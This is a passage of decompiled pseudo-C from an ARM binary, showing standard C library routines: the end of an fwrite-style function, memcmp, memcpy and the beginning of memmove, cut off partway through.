  if ((((__stream->_flags & 0xc0) == 0xc0) || (iVar1 = __stdio_trans2w_o(__stream,0x80), iVar1 == 0)
      ) && (__size != 0 && __n != 0)) {
    uVar4 = __aeabi_uidiv(0xffffffff,__size);
    if ((uint)uVar4 < __n) {
      *(ushort *)&__stream->_flags = (ushort)__stream->_flags | 8;
      iVar1 = __aeabi_read_tp((uint)uVar4,(int)((ulonglong)uVar4 >> 0x20),DAT_0001b110);
      sVar3 = 0;
      *(undefined4 *)(iVar1 + *(int *)(extraout_r2 + 0x1b0f0)) = 0x16;
    }
    else {
      uVar2 = __stdio_fwrite(__ptr,__size * __n,__stream);
      sVar3 = __aeabi_uidiv(uVar2,__size);
    }
  }
  else {
    sVar3 = 0;
  }
  return sVar3;
}

// ---- memcmp @ 0001b120 ----

int memcmp(void *__s1,void *__s2,size_t __n)

{
  byte bVar1;
  byte bVar2;
  byte *pbVar3;
  byte *pbVar4;
  bool bVar5;
  
  if (-1 < (int)(__n - 1)) {
    pbVar4 = (byte *)((int)__s1 + (__n - 1));
    do {
      pbVar3 = (byte *)((int)__s1 + 1);
      bVar1 = *__s1;
      bVar2 = *__s2;
      bVar5 = pbVar4 == pbVar3;
      if (pbVar3 <= pbVar4) {
        bVar5 = (uint)bVar1 == (uint)bVar2;
      }
      __s1 = pbVar3;
      __s2 = (byte *)((int)__s2 + 1);
    } while (bVar5);
    return (uint)bVar1 - (uint)bVar2;
  }
  return 0;
}

// ---- memcpy @ 0001b150 ----
undefined8 memcpy(uint *param_1,uint *param_2,int param_3,uint param_4)

{
  byte bVar1;
  byte *pbVar2;
  uint *puVar3;
  byte *pbVar4;
  byte *pbVar5;
  uint *puVar6;
  uint *puVar7;
  uint *puVar8;
  int iVar9;
  int iVar10;
  int iVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  bool bVar17;
  bool bVar18;
  
  if (param_2 < param_1) {
    param_2 = (uint *)((int)param_2 + param_3);
    param_1 = (uint *)((int)param_1 + param_3);
    iVar9 = param_3 + -4;
    iVar11 = iVar9;
    if (param_3 < 4) goto LAB_00022854;
    uVar13 = (uint)param_1 & 3;
    if (uVar13 != 0) {
      bVar1 = *(byte *)((int)param_2 + -1);
      *(byte *)((int)param_1 + -1) = bVar1;
      puVar6 = (uint *)((int)param_1 + -1);
      puVar3 = (uint *)((int)param_2 + -1);
      if (1 < uVar13) {
        bVar1 = *(byte *)((int)param_2 + -2);
        *(byte *)((int)param_1 + -2) = bVar1;
        puVar6 = (uint *)((int)param_1 + -2);
        puVar3 = (uint *)((int)param_2 + -2);
      }
      param_2 = puVar3;
      param_1 = puVar6;
      if (2 < uVar13) {
        param_2 = (uint *)((int)param_2 + -1);
        bVar1 = *(byte *)param_2;
      }
      param_4 = (uint)bVar1;
      if (2 < uVar13) {
        param_1 = (uint *)((int)param_1 + -1);
        *(byte *)param_1 = bVar1;
      }
      iVar11 = iVar9 - uVar13;
      bVar17 = iVar9 < (int)uVar13;
      iVar9 = iVar11;
      if (bVar17) goto LAB_00022854;
    }
    uVar13 = (uint)param_2 & 3;
    if (uVar13 == 0) {
      iVar10 = iVar9 + -8;
      if (7 < iVar9) {
        iVar9 = iVar9 + -0x1c;
        iVar11 = iVar9;
        if (0x13 < iVar10) {
          do {
            uVar16 = param_2[-2];
            uVar14 = param_2[-3];
            uVar13 = param_2[-4];
            param_1[-1] = param_2[-1];
            param_1[-2] = uVar16;
            param_1[-3] = uVar14;
            param_1[-4] = uVar13;
            puVar6 = param_2 + -5;
            uVar14 = param_2[-6];
            uVar13 = param_2[-7];
            param_2 = param_2 + -8;
            param_4 = *param_2;
            param_1[-5] = *puVar6;
            param_1[-6] = uVar14;
            param_1[-7] = uVar13;
            param_1 = param_1 + -8;
            *param_1 = param_4;
            iVar9 = iVar11 + -0x20;
            bVar17 = 0x1f < iVar11;
            iVar11 = iVar9;
          } while (bVar17);
        }
        if (iVar9 + 0x10 < 0 == SCARRY4(iVar9,0x10)) {
          puVar6 = param_2 + -1;
          uVar14 = param_2[-2];
          uVar13 = param_2[-3];
          param_2 = param_2 + -4;
          param_4 = *param_2;
          param_1[-1] = *puVar6;
          param_1[-2] = uVar14;
          param_1[-3] = uVar13;
          param_1 = param_1 + -4;
          *param_1 = param_4;
          iVar9 = iVar9 + -0x10;
        }
        iVar10 = iVar9 + 0x14;
        if (iVar10 < 0 == SCARRY4(iVar9,0x14)) {
          puVar6 = param_2 + -1;
          uVar13 = param_2[-2];
          param_2 = param_2 + -3;
          param_4 = *param_2;
          param_1[-1] = *puVar6;
          param_1[-2] = uVar13;
          param_1 = param_1 + -3;
          *param_1 = param_4;
          iVar10 = iVar9 + 8;
        }
      }
      iVar11 = iVar10 + 8;
      if (iVar11 < 0 == SCARRY4(iVar10,8)) {
        if (iVar11 < 4) {
          param_2 = param_2 + -1;
          param_4 = *param_2;
        }
        if (iVar10 + 4 < 0 == SBORROW4(iVar11,4)) {
          puVar6 = param_2 + -1;
          param_2 = param_2 + -2;
          uVar13 = *param_2;
          param_1[-1] = *puVar6;
          param_1 = param_1 + -2;
          *param_1 = uVar13;
          iVar11 = iVar10;
        }
        else {
          param_1 = param_1 + -1;
          *param_1 = param_4;
          iVar11 = iVar10 + 4;
        }
      }
      goto LAB_00022854;
    }
    param_2 = (uint *)((uint)param_2 & 0xfffffffc);
    uVar14 = *param_2;
    if (1 < uVar13) {
      if (uVar13 == 2) {
        if (iVar9 < 0xc) {
LAB_00022974:
          do {
            uVar13 = uVar14 << 0x10;
            param_2 = param_2 + -1;
            uVar14 = *param_2;
            param_1 = param_1 + -1;
            *param_1 = uVar13 | uVar14 >> 0x10;
            iVar11 = iVar9 + -4;
            bVar17 = 3 < iVar9;
            iVar9 = iVar11;
          } while (bVar17);
        }
        else {
          iVar9 = iVar9 + -0xc;
          do {
            iVar10 = iVar9;
            uVar13 = uVar14 << 0x10;
            uVar15 = param_2[-1];
            uVar12 = param_2[-2];
            uVar16 = param_2[-3];
            param_2 = param_2 + -4;
            uVar14 = *param_2;
            param_1[-1] = uVar13 | uVar15 >> 0x10;
            param_1[-2] = uVar15 << 0x10 | uVar12 >> 0x10;
            param_1[-3] = uVar12 << 0x10 | uVar16 >> 0x10;
            param_1 = param_1 + -4;
            *param_1 = uVar16 << 0x10 | uVar14 >> 0x10;
            iVar9 = iVar10 + -0x10;
          } while (0xf < iVar10);
          iVar11 = iVar10 + -4;
          iVar9 = iVar11;
          if (iVar11 < 0 == SCARRY4(iVar10 + -0x10,0xc)) goto LAB_00022974;
        }
        param_2 = (uint *)((int)param_2 + 2);
        goto LAB_00022854;
      }
      if (iVar9 < 0xc) {
LAB_00022908:
        do {
          uVar13 = uVar14 << 8;
          param_2 = param_2 + -1;
          uVar14 = *param_2;
          param_1 = param_1 + -1;
          *param_1 = uVar13 | uVar14 >> 0x18;
          iVar11 = iVar9 + -4;
          bVar17 = 3 < iVar9;
          iVar9 = iVar11;
        } while (bVar17);
      }
      else {
        iVar9 = iVar9 + -0xc;
        do {
          iVar10 = iVar9;
          uVar13 = uVar14 << 8;
          uVar15 = param_2[-1];
          uVar12 = param_2[-2];
          uVar16 = param_2[-3];
          param_2 = param_2 + -4;
          uVar14 = *param_2;
          param_1[-1] = uVar13 | uVar15 >> 0x18;
          param_1[-2] = uVar15 << 8 | uVar12 >> 0x18;
          param_1[-3] = uVar12 << 8 | uVar16 >> 0x18;
          param_1 = param_1 + -4;
          *param_1 = uVar16 << 8 | uVar14 >> 0x18;
          iVar9 = iVar10 + -0x10;
        } while (0xf < iVar10);
        iVar11 = iVar10 + -4;
        iVar9 = iVar11;
        if (iVar11 < 0 == SCARRY4(iVar10 + -0x10,0xc)) goto LAB_00022908;
      }
      param_2 = (uint *)((int)param_2 + 3);
      goto LAB_00022854;
    }
    if (iVar9 < 0xc) {
LAB_000229e0:
      do {
        uVar13 = uVar14 << 0x18;
        param_2 = param_2 + -1;
        uVar14 = *param_2;
        param_1 = param_1 + -1;
        *param_1 = uVar13 | uVar14 >> 8;
        iVar11 = iVar9 + -4;
        bVar17 = 3 < iVar9;
        iVar9 = iVar11;
      } while (bVar17);
    }
    else {
      iVar9 = iVar9 + -0xc;
      do {
        iVar10 = iVar9;
        uVar13 = uVar14 << 0x18;
        uVar15 = param_2[-1];
        uVar12 = param_2[-2];
        uVar16 = param_2[-3];
        param_2 = param_2 + -4;
        uVar14 = *param_2;
        param_1[-1] = uVar13 | uVar15 >> 8;
        param_1[-2] = uVar15 << 0x18 | uVar12 >> 8;
        param_1[-3] = uVar12 << 0x18 | uVar16 >> 8;
        param_1 = param_1 + -4;
        *param_1 = uVar16 << 0x18 | uVar14 >> 8;
        iVar9 = iVar10 + -0x10;
      } while (0xf < iVar10);
      iVar11 = iVar10 + -4;
      iVar9 = iVar11;
      if (iVar11 < 0 == SCARRY4(iVar10 + -0x10,0xc)) goto LAB_000229e0;
    }
    param_2 = (uint *)((int)param_2 + 1);
LAB_00022854:
    iVar9 = iVar11 + 4;
    if (iVar11 != -4) {
      bVar17 = iVar11 + 2 < 0;
      pbVar4 = (byte *)((int)param_2 + -1);
      bVar1 = *pbVar4;
      pbVar2 = (byte *)((int)param_1 + -1);
      *pbVar2 = bVar1;
      if (1 < iVar9) {
        pbVar4 = (byte *)((int)param_2 + -2);
        bVar1 = *pbVar4;
      }
      if (bVar17 == SBORROW4(iVar9,2)) {
        pbVar2 = (byte *)((int)param_1 + -2);
        *pbVar2 = bVar1;
      }
      if (iVar9 != 2 && bVar17 == SBORROW4(iVar9,2)) {
        pbVar4 = pbVar4 + -1;
        pbVar2 = pbVar2 + -1;
        *pbVar2 = *pbVar4;
      }
      return CONCAT44(pbVar4,pbVar2);
    }
    return CONCAT44(param_2,param_1);
  }
  if (param_2 == param_1) {
    return CONCAT44(param_2,param_1);
  }
  iVar9 = param_3 + -4;
  puVar6 = param_1;
  iVar11 = iVar9;
  if (param_3 < 4) goto LAB_0002260c;
  if (((uint)param_1 & 3) == 0) {
    uVar13 = (uint)param_2 & 3;
    puVar3 = param_1;
  }
  else {
    iVar11 = -((uint)param_1 & 3);
    iVar10 = iVar11 + 4;
    bVar18 = SBORROW4(iVar10,2);
    bVar17 = iVar11 + 2 < 0;
    bVar1 = (byte)*param_2;
    *(byte *)param_1 = bVar1;
    puVar6 = (uint *)((int)param_2 + 1);
    if (1 < iVar10) {
      puVar6 = (uint *)((int)param_2 + 2);
      bVar1 = *(byte *)((int)param_2 + 1);
    }
    puVar3 = (uint *)((int)param_1 + 1);
    if (bVar17 == bVar18) {
      puVar3 = (uint *)((int)param_1 + 2);
      *(byte *)((int)param_1 + 1) = bVar1;
    }
    param_2 = puVar6;
    if (iVar10 != 2 && bVar17 == bVar18) {
      param_2 = (uint *)((int)puVar6 + 1);
      bVar1 = (byte)*puVar6;
    }
    param_4 = (uint)bVar1;
    puVar6 = puVar3;
    if (iVar10 != 2 && bVar17 == bVar18) {
      puVar6 = (uint *)((int)puVar3 + 1);
      *(byte *)puVar3 = bVar1;
    }
    iVar11 = iVar9 - iVar10;
    if (iVar9 < iVar10) goto LAB_0002260c;
    uVar13 = (uint)param_2 & 3;
    iVar9 = iVar11;
    puVar3 = puVar6;
  }
  if (uVar13 == 0) {
    iVar10 = iVar9 + -8;
    if (7 < iVar9) {
      iVar9 = iVar9 + -0x1c;
      if (0x13 < iVar10) {
        do {
          iVar11 = iVar9;
          puVar7 = param_2;
          puVar6 = puVar3;
          uVar13 = puVar7[1];
          uVar14 = puVar7[2];
          uVar16 = puVar7[3];
          *puVar6 = *puVar7;
          puVar6[1] = uVar13;
          puVar6[2] = uVar14;
          puVar6[3] = uVar16;
          param_4 = puVar7[4];
          uVar13 = puVar7[5];
          uVar14 = puVar7[6];
          uVar16 = puVar7[7];
          param_2 = puVar7 + 8;
          puVar6[4] = param_4;
          puVar6[5] = uVar13;
          puVar6[6] = uVar14;
          puVar6[7] = uVar16;
          puVar3 = puVar6 + 8;
          iVar9 = iVar11 + -0x20;
        } while (0x1f < iVar11);
        if (iVar11 + -0x10 < 0 == SCARRY4(iVar9,0x10)) {
          param_4 = *param_2;
          uVar13 = puVar7[9];
          uVar14 = puVar7[10];
          uVar16 = puVar7[0xb];
          param_2 = puVar7 + 0xc;
          *puVar3 = param_4;
          puVar6[9] = uVar13;
          puVar6[10] = uVar14;
          puVar6[0xb] = uVar16;
          puVar3 = puVar6 + 0xc;
          iVar9 = iVar11 + -0x30;
        }
      }
      bVar18 = SCARRY4(iVar9,0x14);
      iVar10 = iVar9 + 0x14;
      bVar17 = iVar10 < 0;
      do {
        if (bVar17 == bVar18) {
          param_4 = *param_2;
          uVar13 = param_2[1];
          uVar14 = param_2[2];
          param_2 = param_2 + 3;
          *puVar3 = param_4;
          puVar3[1] = uVar13;
          puVar3[2] = uVar14;
          puVar3 = puVar3 + 3;
          bVar18 = SBORROW4(iVar10,0xc);
          iVar10 = iVar10 + -0xc;
          bVar17 = iVar10 < 0;
        }
      } while (bVar17 == bVar18);
    }
    iVar11 = iVar10 + 8;
    puVar6 = puVar3;
    if (iVar11 < 0 == SCARRY4(iVar10,8)) {
      if (iVar11 < 4) {
        param_4 = *param_2;
        param_2 = param_2 + 1;
      }
      if (iVar10 + 4 < 0 == SBORROW4(iVar11,4)) {
        uVar13 = *param_2;
        uVar14 = param_2[1];
        param_2 = param_2 + 2;
        *puVar3 = uVar13;
        puVar3[1] = uVar14;
        puVar6 = puVar3 + 2;
        iVar11 = iVar10;
      }
      else {
        puVar6 = puVar3 + 1;
        *puVar3 = param_4;
        iVar11 = iVar10 + 4;
      }
    }
    goto LAB_0002260c;
  }
  puVar7 = (uint *)((uint)param_2 & 0xfffffffc) + 1;
  uVar14 = *(uint *)((uint)param_2 & 0xfffffffc);
  if (uVar13 < 3) {
    if (uVar13 == 2) {
      puVar8 = puVar7;
      if (iVar9 < 0xc) {
LAB_00022738:
        do {
          uVar13 = uVar14 >> 0x10;
          puVar7 = puVar8 + 1;
          uVar14 = *puVar8;
          puVar6 = puVar3 + 1;
          *puVar3 = uVar13 | uVar14 << 0x10;
          iVar11 = iVar9 + -4;
          bVar17 = 3 < iVar9;
          puVar3 = puVar6;
          puVar8 = puVar7;
          iVar9 = iVar11;
        } while (bVar17);
      }
      else {
        iVar9 = iVar9 + -0xc;
        do {
          iVar10 = iVar9;
          uVar13 = uVar14 >> 0x10;
          uVar16 = *puVar7;
          uVar12 = puVar7[1];
          uVar15 = puVar7[2];
          uVar14 = puVar7[3];
          puVar7 = puVar7 + 4;
          *puVar3 = uVar13 | uVar16 << 0x10;
          puVar3[1] = uVar16 >> 0x10 | uVar12 << 0x10;
          puVar3[2] = uVar12 >> 0x10 | uVar15 << 0x10;
          puVar3[3] = uVar15 >> 0x10 | uVar14 << 0x10;
          puVar3 = puVar3 + 4;
          iVar9 = iVar10 + -0x10;
        } while (0xf < iVar10);
        iVar11 = iVar10 + -4;
        puVar6 = puVar3;
        puVar8 = puVar7;
        iVar9 = iVar11;
        if (iVar11 < 0 == SCARRY4(iVar10 + -0x10,0xc)) goto LAB_00022738;
      }
      param_2 = (uint *)((int)puVar7 + -2);
      goto LAB_0002260c;
    }
    puVar8 = puVar7;
    if (iVar9 < 0xc) {
LAB_000226cc:
      do {
        uVar13 = uVar14 >> 8;
        puVar7 = puVar8 + 1;
        uVar14 = *puVar8;
        puVar6 = puVar3 + 1;
        *puVar3 = uVar13 | uVar14 << 0x18;
        iVar11 = iVar9 + -4;
        bVar17 = 3 < iVar9;
        puVar3 = puVar6;
        puVar8 = puVar7;
        iVar9 = iVar11;
      } while (bVar17);
    }
    else {
      iVar9 = iVar9 + -0xc;
      do {
        iVar10 = iVar9;
        uVar13 = uVar14 >> 8;
        uVar16 = *puVar7;
        uVar12 = puVar7[1];
        uVar15 = puVar7[2];
        uVar14 = puVar7[3];
        puVar7 = puVar7 + 4;
        *puVar3 = uVar13 | uVar16 << 0x18;
        puVar3[1] = uVar16 >> 8 | uVar12 << 0x18;
        puVar3[2] = uVar12 >> 8 | uVar15 << 0x18;
        puVar3[3] = uVar15 >> 8 | uVar14 << 0x18;
        puVar3 = puVar3 + 4;
        iVar9 = iVar10 + -0x10;
      } while (0xf < iVar10);
      iVar11 = iVar10 + -4;
      puVar6 = puVar3;
      puVar8 = puVar7;
      iVar9 = iVar11;
      if (iVar11 < 0 == SCARRY4(iVar10 + -0x10,0xc)) goto LAB_000226cc;
    }
    param_2 = (uint *)((int)puVar7 + -3);
    goto LAB_0002260c;
  }
  puVar8 = puVar7;
  if (iVar9 < 0xc) {
LAB_000227a4:
    do {
      uVar13 = uVar14 >> 0x18;
      puVar7 = puVar8 + 1;
      uVar14 = *puVar8;
      puVar6 = puVar3 + 1;
      *puVar3 = uVar13 | uVar14 << 8;
      iVar11 = iVar9 + -4;
      bVar17 = 3 < iVar9;
      puVar3 = puVar6;
      puVar8 = puVar7;
      iVar9 = iVar11;
    } while (bVar17);
  }
  else {
    iVar9 = iVar9 + -0xc;
    do {
      iVar10 = iVar9;
      uVar13 = uVar14 >> 0x18;
      uVar16 = *puVar7;
      uVar12 = puVar7[1];
      uVar15 = puVar7[2];
      uVar14 = puVar7[3];
      puVar7 = puVar7 + 4;
      *puVar3 = uVar13 | uVar16 << 8;
      puVar3[1] = uVar16 >> 0x18 | uVar12 << 8;
      puVar3[2] = uVar12 >> 0x18 | uVar15 << 8;
      puVar3[3] = uVar15 >> 0x18 | uVar14 << 8;
      puVar3 = puVar3 + 4;
      iVar9 = iVar10 + -0x10;
    } while (0xf < iVar10);
    iVar11 = iVar10 + -4;
    puVar6 = puVar3;
    puVar8 = puVar7;
    iVar9 = iVar11;
    if (iVar11 < 0 == SCARRY4(iVar10 + -0x10,0xc)) goto LAB_000227a4;
  }
  param_2 = (uint *)((int)puVar7 + -1);
LAB_0002260c:
  iVar9 = iVar11 + 4;
  if (iVar11 != -4) {
    bVar17 = iVar11 + 2 < 0;
    bVar1 = (byte)*param_2;
    *(byte *)puVar6 = bVar1;
    pbVar4 = (byte *)((int)param_2 + 1);
    if (1 < iVar9) {
      pbVar4 = (byte *)((int)param_2 + 2);
      bVar1 = *(byte *)((int)param_2 + 1);
    }
    pbVar2 = (byte *)((int)puVar6 + 1);
    if (bVar17 == SBORROW4(iVar9,2)) {
      pbVar2 = (byte *)((int)puVar6 + 2);
      *(byte *)((int)puVar6 + 1) = bVar1;
    }
    pbVar5 = pbVar4;
    if (iVar9 != 2 && bVar17 == SBORROW4(iVar9,2)) {
      pbVar5 = pbVar4 + 1;
      *pbVar2 = *pbVar4;
    }
    return CONCAT44(pbVar5,param_1);
  }
  return CONCAT44(param_2,param_1);
}

// ---- memmove @ 0001b160 ----
undefined8 memmove(uint *param_1,uint *param_2,int param_3,uint param_4)

{
  byte bVar1;
  byte *pbVar2;
  uint *puVar3;
  byte *pbVar4;
  byte *pbVar5;
  uint *puVar6;
  uint *puVar7;
  uint *puVar8;
  int iVar9;
  int iVar10;
  int iVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  bool bVar17;
  bool bVar18;
  
  if (param_2 < param_1) {
    param_2 = (uint *)((int)param_2 + param_3);
    param_1 = (uint *)((int)param_1 + param_3);
    iVar9 = param_3 + -4;
    iVar11 = iVar9;
    if (param_3 < 4) goto LAB_00022854;
    uVar13 = (uint)param_1 & 3;
    if (uVar13 != 0) {
      bVar1 = *(byte *)((int)param_2 + -1);
      *(byte *)((int)param_1 + -1) = bVar1;
      puVar6 = (uint *)((int)param_1 + -1);
      puVar3 = (uint *)((int)param_2 + -1);
      if (1 < uVar13) {
        bVar1 = *(byte *)((int)param_2 + -2);
        *(byte *)((int)param_1 + -2) = bVar1;
        puVar6 = (uint *)((int)param_1 + -2);
        puVar3 = (uint *)((int)param_2 + -2);
      }
      param_2 = puVar3;
      param_1 = puVar6;
      if (2 < uVar13) {
        param_2 = (uint *)((int)param_2 + -1);
        bVar1 = *(byte *)param_2;
      }
      param_4 = (uint)bVar1;
      if (2 < uVar13) {
        param_1 = (uint *)((int)param_1 + -1);
        *(byte *)param_1 = bVar1;
      }
      iVar11 = iVar9 - uVar13;
      bVar17 = iVar9 < (int)uVar13;
      iVar9 = iVar11;
      if (bVar17) goto LAB_00022854;
    }
    uVar13 = (uint)param_2 & 3;
    if (uVar13 == 0) {
      iVar10 = iVar9 + -8;
      if (7 < iVar9) {
        iVar9 = iVar9 + -0x1c;
        iVar11 = iVar9;
        if (0x13 < iVar10) {
          do {
            uVar16 = param_2[-2];
            uVar14 = param_2[-3];
            uVar13 = param_2[-4];
            param_1[-1] = param_2[-1];
            param_1[-2] = uVar16;
            param_1[-3] = uVar14;
            param_1[-4] = uVar13;
            puVar6 = param_2 + -5;
            uVar14 = param_2[-6];
            uVar13 = param_2[-7];
            param_2 = param_2 + -8;
            param_4 = *param_2;
            param_1[-5] = *puVar6;
            param_1[-6] = uVar14;
            param_1[-7] = uVar13;
            param_1 = param_1 + -8;
            *param_1 = param_4;
            iVar9 = iVar11 + -0x20;
            bVar17 = 0x1f < iVar11;
            iVar11 = iVar9;
          } while (bVar17);
        }
        if (iVar9 + 0x10 < 0 == SCARRY4(iVar9,0x10)) {
          puVar6 = param_2 + -1;
          uVar14 = param_2[-2];
          uVar13 = param_2[-3];
          param_2 = param_2 + -4;
          param_4 = *param_2;
          param_1[-1] = *puVar6;
          param_1[-2] = uVar14;
          param_1[-3] = uVar13;
          param_1 = param_1 + -4;
          *param_1 = param_4;
          iVar9 = iVar9 + -0x10;
        }
        iVar10 = iVar9 + 0x14;
        if (iVar10 < 0 == SCARRY4(iVar9,0x14)) {
          puVar6 = param_2 + -1;
          uVar13 = param_2[-2];
          param_2 = param_2 + -3;
          param_4 = *param_2;
          param_1[-1] = *puVar6;
          param_1[-2] = uVar13;
          param_1 = param_1 + -3;
          *param_1 = param_4;
          iVar10 = iVar9 + 8;
        }
      }
      iVar11 = iVar10 + 8;
      if (iVar11 < 0 == SCARRY4(iVar10,8)) {
        if (iVar11 < 4) {
          param_2 = param_2 + -1;
          param_4 = *param_2;
        }
        if (iVar10 + 4 < 0 == SBORROW4(iVar11,4)) {
          puVar6 = param_2 + -1;
          param_2 = param_2 + -2;
          uVar13 = *param_2;
          param_1[-1] = *puVar6;
          param_1 = param_1 + -2;
          *param_1 = uVar13;
          iVar11 = iVar10;
        }
        else {
          param_1 = param_1 + -1;
          *param_1 = param_4;
          iVar11 = iVar10 + 4;
        }
      }
      goto LAB_00022854;
    }
    param_2 = (uint *)((uint)param_2 & 0xfffffffc);
    uVar14 = *param_2;
    if (1 < uVar13) {
      if (uVar13 == 2) {
        if (iVar9 < 0xc) {
LAB_00022974:
          do {
            uVar13 = uVar14 << 0x10;
            param_2 = param_2 + -1;
            uVar14 = *param_2;
            param_1 = param_1 + -1;
            *param_1 = uVar13 | uVar14 >> 0x10;
            iVar11 = iVar9 + -4;
            bVar17 = 3 < iVar9;
            iVar9 = iVar11;
          } while (bVar17);
        }
        else {
          iVar9 = iVar9 + -0xc;
          do {
            iVar10 = iVar9;
            uVar13 = uVar14 << 0x10;
            uVar15 = param_2[-1];
            uVar12 = param_2[-2];
            uVar16 = param_2[-3];
            param_2 = param_2 + -4;
            uVar14 = *param_2;
            param_1[-1] = uVar13 | uVar15 >> 0x10;
            param_1[-2] = uVar15 << 0x10 | uVar12 >> 0x10;
            param_1[-3] = uVar12 << 0x10 | uVar16 >> 0x10;
            param_1 = param_1 + -4;
            *param_1 = uVar16 << 0x10 | uVar14 >> 0x10;
            iVar9 = iVar10 + -0x10;
          } while (0xf < iVar10);
          iVar11 = iVar10 + -4;
          iVar9 = iVar11;
          if (iVar11 < 0 == SCARRY4(iVar10 + -0x10,0xc)) goto LAB_00022974;
        }
        param_2 = (uint *)((int)param_2 + 2);
        goto LAB_00022854;
      }
      if (iVar9 < 0xc) {
LAB_00022908:
        do {
          uVar13 = uVar14 << 8;
          param_2 = param_2 + -1;
          uVar14 = *param_2;
          param_1 = param_1 + -1;
          *param_1 = uVar13 | uVar14 >> 0x18;
          iVar11 = iVar9 + -4;
          bVar17 = 3 < iVar9;
          iVar9 = iVar11;
        } while (bVar17);
      }
      else {
        iVar9 = iVar9 + -0xc;
        do {
          iVar10 = iVar9;
          uVar13 = uVar14 << 8;
          uVar15 = param_2[-1];
          uVar12 = param_2[-2];
          uVar16 = param_2[-3];
          param_2 = param_2 + -4;
          uVar14 = *param_2;
          param_1[-1] = uVar13 | uVar15 >> 0x18;
          param_1[-2] = uVar15 << 8 | uVar12 >> 0x18;
          param_1[-3] = uVar12 << 8 | uVar16 >> 0x18;
          param_1 = param_1 + -4;
          *param_1 = uVar16 << 8 | uVar14 >> 0x18;
          iVar9 = iVar10 + -0x10;
        } while (0xf < iVar10);
        iVar11 = iVar10 + -4;
        iVar9 = iVar11;
        if (iVar11 < 0 == SCARRY4(iVar10 + -0x10,0xc)) goto LAB_00022908;
      }
      param_2 = (uint *)((int)param_2 + 3);
      goto LAB_00022854;
    }
    if (iVar9 < 0xc) {
LAB_000229e0:
      do {
        uVar13 = uVar14 << 0x18;
        param_2 = param_2 + -1;
        uVar14 = *param_2;
        param_1 = param_1 + -1;
        *param_1 = uVar13 | uVar14 >> 8;
        iVar11 = iVar9 + -4;
        bVar17 = 3 < iVar9;
        iVar9 = iVar11;
      } while (bVar17);
    }
    else {
      iVar9 = iVar9 + -0xc;
      do {
        iVar10 = iVar9;
        uVar13 = uVar14 << 0x18;
        uVar15 = param_2[-1];
        uVar12 = param_2[-2];
        uVar16 = param_2[-3];
        param_2 = param_2 + -4;
        uVar14 = *param_2;
        param_1[-1] = uVar13 | uVar15 >> 8;
        param_1[-2] = uVar15 << 0x18 | uVar12 >> 8;
        param_1[-3] = uVar12 << 0x18 | uVar16 >> 8;
        param_1 = param_1 + -4;
        *param_1 = uVar16 << 0x18 | uVar14 >> 8;
        iVar9 = iVar10 + -0x10;
      } while (0xf < iVar10);
      iVar11 = iVar10 + -4;
      iVar9 = iVar11;
      if (iVar11 < 0 == SCARRY4(iVar10 + -0x10,0xc)) goto LAB_000229e0;
    }
    param_2 = (uint *)((int)param_2 + 1);
LAB_00022854:
    iVar9 = iVar11 + 4;
    if (iVar11 != -4) {
      bVar17 = iVar11 + 2 < 0;
      pbVar4 = (byte *)((int)param_2 + -1);
      bVar1 = *pbVar4;
      pbVar2 = (byte *)((int)param_1 + -1);
      *pbVar2 = bVar1;
      if (1 < iVar9) {
        pbVar4 = (byte *)((int)param_2 + -2);
        bVar1 = *pbVar4;
      }
      if (bVar17 == SBORROW4(iVar9,2)) {
        pbVar2 = (byte *)((int)param_1 + -2);
        *pbVar2 = bVar1;
      }
      if (iVar9 != 2 && bVar17 == SBORROW4(iVar9,2)) {
        pbVar4 = pbVar4 + -1;
        pbVar2 = pbVar2 + -1;
        *pbVar2 = *pbVar4;
      }
      return CONCAT44(pbVar4,pbVar2);
    }
    return CONCAT44(param_2,param_1);
  }
  if (param_2 == param_1) {
    return CONCAT44(param_2,param_1);
  }
  iVar9 = param_3 + -4;
  puVar6 = param_1;
  iVar11 = iVar9;
  if (param_3 < 4) goto LAB_0002260c;
  if (((uint)param_1 & 3) == 0) {
    uVar13 = (uint)param_2 & 3;
    puVar3 = param_1;
  }
  else {
    iVar11 = -((uint)param_1 & 3);
    iVar10 = iVar11 + 4;
    bVar18 = SBORROW4(iVar10,2);
    bVar17 = iVar11 + 2 < 0;
    bVar1 = (byte)*param_2;
    *(byte *)param_1 = bVar1;
    puVar6 = (uint *)((int)param_2 + 1);
    if (1 < iVar10) {
      puVar6 = (uint *)((int)param_2 + 2);
      bVar1 = *(byte *)((int)param_2 + 1);
    }
    puVar3 = (uint *)((int)param_1 + 1);
    if (bVar17 == bVar18) {
      puVar3 = (uint *)((int)param_1 + 2);
      *(byte *)((int)param_1 + 1) = bVar1;
    }
    param_2 = puVar6;
    if (iVar10 != 2 && bVar17 == bVar18) {
      param_2 = (uint *)((int)puVar6 + 1);
      bVar1 = (byte)*puVar6;
    }
    param_4 = (uint)bVar1;
    puVar6 = puVar3;
    if (iVar10 != 2 && bVar17 == bVar18) {
      puVar6 = (uint *)((int)puVar3 + 1);
      *(byte *)puVar3 = bVar1;
    }
    iVar11 = iVar9 - iVar10;
    if (iVar9 < iVar10) goto LAB_0002260c;
    uVar13 = (uint)param_2 & 3;
    iVar9 = iVar11;
    puVar3 = puVar6;
  }
  if (uVar13 == 0) {
    iVar10 = iVar9 + -8;
    if (7 < iVar9) {
      iVar9 = iVar9 + -0x1c;
      if (0x13 < iVar10) {
        do {
          iVar11 = iVar9;
          puVar7 = param_2;
          puVar6 = puVar3;
          uVar13 = puVar7[1];
          uVar14 = puVar7[2];
          uVar16 = puVar7[3];
          *puVar6 = *puVar7;
          puVar6[1] = uVar13;
          puVar6[2] = uVar14;
          puVar6[3] = uVar16;
          param_4 = puVar7[4];
          uVar13 = puVar7[5];
          uVar14 = puVar7[6];
          uVar16 = puVar7[7];
          param_2 = puVar7 + 8;
          puVar6[4] = param_4;
          puVar6[5] = uVar13;
          puVar6[6] = uVar14;
          puVar6[7] = uVar16;
          puVar3 = puVar6 + 8;
          iVar9 = iVar11 + -0x20;
        } while (0x1f < iVar11);
        if (iVar11 + -0x10 < 0 == SCARRY4(iVar9,0x10)) {
          param_4 = *param_2;
          uVar13 = puVar7[9];
          uVar14 = puVar7[10];
          uVar16 = puVar7[0xb];
          param_2 = puVar7 + 0xc;
          *puVar3 = param_4;
          puVar6[9] = uVar13;
          puVar6[10] = uVar14;
          puVar6[0xb] = uVar16;
          puVar3 = puVar6 + 0xc;
          iVar9 = iVar11 + -0x30;
        }
      }
